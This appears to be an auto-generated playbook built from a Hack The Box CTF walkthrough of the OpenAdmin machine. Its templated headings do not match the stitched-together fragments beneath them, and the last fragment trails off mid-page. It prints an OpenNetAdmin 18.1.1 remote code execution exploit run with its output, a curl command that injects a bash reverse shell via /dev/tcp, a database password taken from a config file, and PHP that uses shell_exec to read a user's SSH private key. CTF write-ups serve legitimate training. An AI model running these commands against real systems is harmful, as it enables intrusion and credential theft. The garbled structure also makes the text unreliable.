# Imported HTML

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-26B5671A9969C64E`
> Repository: jesusgavancho/ctf11
> Original path: Hackthebox/Soluciones/Machines/Easy/OpenAdmin/Walkthrough.md
> Source: https://github.com/jesusgavancho/ctf11/blob/01e0979f6ff8b9a2c2e1c1184691caa743fb06ba/Hackthebox/Soluciones/Machines/Easy/OpenAdmin/Walkthrough.md
> License: MIT
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `encoding`
**Platform:** CTF 11
**Difficulty:** 

## Description

Public ctf 11 write-up for Imported HTML.

## Concept

Public ctf 11 write-up for Imported HTML.

## Objective

Reproduce the documented solution for Imported HTML and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Documented command 1
- Documented command 2
- Documented command 3
- Documented command 4

## Tools

curl, python, file, john, openssl, git

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

```bash
python3 ona-rce.py check http://{target_ip}/ona/
[*] OpenNetAdmin 18.1.1 - Remote Code Execution
[+] Connecting !
[+] The remote host is vulnerable!

python3 ona-rce.py exploit http://{target_ip}/ona/
[*] OpenNetAdmin 18.1.1 - Remote Code Execution
[+] Connecting !
[+] Connected Successfully!
sh$ id
uid=33(www-data) gid=33(www-data) groups=33(www-data)

Then we get the shell of www-data
```

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

```bash
curl -s -d "xajax=window_submit&xajaxr=1574117726710&xajaxargs[]=tooltips&xajaxargs[]=ip%3D%3E;bash -c 'bash -i >%26 /dev/tcp/{target_ip}/443 0>%261'&xajaxargs[]=ping" http
://{target_ip}/ona/

or

use the exploit-db script
shell.sh http://{target_ip}/ona
bash -c 'bash -i >%26 /dev/tcp/{target_ip}/443 0>%261'
```

### exploitation: Documented command 3

Run the documented command 3 and inspect its output.

Documented artifact:
/* Include Files: Functions */
 "inc_functions" => "$include/functions_general.inc.php",
 "inc_functions_gui" => "$include/functions_gui.inc.php",
 "inc_functions_db" => "$include/functions_db.inc.php",
 "inc_functions_auth" => "$include/functions_auth.inc.php",
 "inc_db_sessions" => "$include/adodb_sessions.inc.php",
 "inc_adodb" => "$include/adodb/adodb.inc.php",
 "inc_adodb_xml" => "$include/adodb/adodb-xmlschema03.inc.php",
 "inc_xajax_stuff" => "$include/xajax_setup.inc.php",
 "inc_diff" => "$include/DifferenceEngine.php",

### exploitation: Documented command 4

Run the documented command 4 and inspect its output.

Documented artifact:
ona_contexts=array (
 'DEFAULT' => 
 array (
 'databases' => 
 array (
 0 => 
 array (
 'db_type' => 'mysqli',
 'db_host' => 'localhost',
 'db_login' => 'ona_sys',
 'db_passwd' => 'n1nj4W4rri0R!',
 'db_database' => 'ona_default',
 'db_debug' => false,
 ),
 ),
 'description' => 'Default data context',
 'context_color' => '#D3DBFF',
 ),
);

### exploitation: Documented command 5

Run the documented command 5 and inspect its output.

**Expected:** id
uid=1000(jimmy) gid=1000(jimmy) groups=1000(jimmy),1002(internal)

### exploitation: Documented command 6

Run the documented command 6 and inspect its output.

**Expected:** php session_start(); if (!isset ($_SESSION['username'])) { header("Location: /index.php"); }; 
# Open Admin Trusted
# OpenAdmin
$output = shell_exec('cat /home/joanna/.ssh/id_rsa');
echo "

### Don't forget your "ninja" password

Click here to logout

[Session](logout.php)

## Source

- Repository: `jesusgavancho/ctf11`
- Path: `Hackthebox/Soluciones/Machines/Easy/OpenAdmin/Walkthrough.md`
- Commit: `01e0979f6ff8b9a2c2e1c1184691caa743fb06ba`
- URL: https://github.com/jesusgavancho/ctf11/blob/01e0979f6ff8b9a2c2e1c1184691caa743fb06ba/Hackthebox/Soluciones/Machines/Easy/OpenAdmin/Walkthrough.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
